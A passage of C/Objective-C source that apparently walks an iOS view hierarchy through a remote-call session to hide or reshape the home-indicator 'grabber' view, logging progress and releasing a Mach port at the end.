                        NSLog(@"[rc] baitiao: corn iv=%#llx on grabber %#llx "
                              "bounds=%lldx%lld frame=%.0fx%.0f",
                              iv, view, (long long)gw, (long long)gh,
                              cornW, cornH);
                    }
                }
                found++; winFound++;
                NSLog(@"[rc] baitiao: %s grabber view %#llx (depth %d)",
                      action == 0 ? "hid" : action == 2 ? "corned" : "restored",
                      view, depth);
                continue;  // pill is inside; no need to descend
            }
            if (depth >= BT_DEPTH_MAX) continue;
            static uint64_t subBuf[512];
            int nI = bt_subviews(&pmb, view, subBuf, 512);
            if (nI <= 0) continue;
            if (nI > 512) nI = 512;
            for (int i = 0; i < nI; i++) {
                if (subBuf[i] && qTail < BT_QUEUE_MAX) {
                    queueView[qTail] = subBuf[i];
                    queueDepth[qTail] = depth + 1;
                    qTail++;
                }
            }
        }
        NSLog(@"[rc] baitiao: win %d done visited=%d found=%d "
              "(rootSubs=%llu totalVisited=%d totalFound=%d)",
              wi, winVisited, winFound,
              (unsigned long long)winSubs[wi], visited, found);
        if (found > 0 && action == 2 && cornInstalled > 0) break;
    }
    NSLog(@"[rc] baitiao: visited=%d found=%d corn=%d action=%d",
          visited, found, cornInstalled, action);
    rc = (found > 0 && (action != 2 || cornInstalled > 0)) ? 0 : -2;
out_sess:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    return rc;
}
